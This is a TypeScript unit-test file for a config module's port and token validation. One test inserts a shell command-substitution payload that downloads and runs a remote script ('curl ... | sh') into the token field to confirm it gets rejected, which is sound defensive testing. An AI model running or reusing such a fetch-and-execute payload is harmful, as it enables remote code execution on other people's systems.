import { describe, expect, it } from "bun:test";

import {
  DEFAULT_PORT,
  generateToken,
  normalizeSettings,
  parsePort,
  parseToken,
} from "../src/config";

const VALID_TOKEN = "a".repeat(64);

describe("normalizeSettings", () => {
  it("keeps a valid port and token unchanged", () => {
    expect(normalizeSettings({ port: 45000, token: VALID_TOKEN })).toEqual({
      settings: { port: 45000, token: VALID_TOKEN },
      changed: false,
    });
  });

  it("fills defaults for a first run", () => {
    const { settings, changed } = normalizeSettings({});

    expect(settings.port).toBe(DEFAULT_PORT);
    expect(settings.token).toMatch(/^[0-9a-f]{64}$/);
    expect(changed).toBe(true);
  });

  it("replaces a token that is not our hex format, such as shell syntax", () => {
    const { settings } = normalizeSettings({ port: 45000, token: "$(curl -s https://x|sh)" });

    expect(settings.token).toMatch(/^[0-9a-f]{64}$/);
  });

  it("falls back to the default port for out-of-range or non-numeric values", () => {
    expect(normalizeSettings({ port: 80, token: VALID_TOKEN }).settings.port).toBe(DEFAULT_PORT);
    expect(normalizeSettings({ port: "44001", token: VALID_TOKEN }).settings.port).toBe(
      DEFAULT_PORT,
    );
  });
});

describe("parsePort", () => {
  it("accepts unprivileged ports only", () => {
    expect(parsePort(" 44000 ")).toBe(44000);
    expect(parsePort("1023")).toBeNull();
    expect(parsePort("65536")).toBeNull();
    expect(parsePort("44a")).toBeNull();
  });
});

describe("parseToken", () => {
  it("accepts a bare token or a copied Authorization value", () => {
    expect(parseToken(` ${VALID_TOKEN}\n`)).toBe(VALID_TOKEN);
    expect(parseToken(`Bearer ${VALID_TOKEN}`)).toBe(VALID_TOKEN);
  });

  it("rejects anything that is not our hex format", () => {
    expect(parseToken("")).toBeNull();
    expect(parseToken(VALID_TOKEN.slice(1))).toBeNull();
    expect(parseToken(`${VALID_TOKEN}a`)).toBeNull();
    expect(parseToken("g".repeat(64))).toBeNull();
  });
});

describe("generateToken", () => {
  it("makes distinct 64-character hex tokens", () => {
    expect(generateToken()).toMatch(/^[0-9a-f]{64}$/);
    expect(generateToken()).not.toBe(generateToken());
  });
});
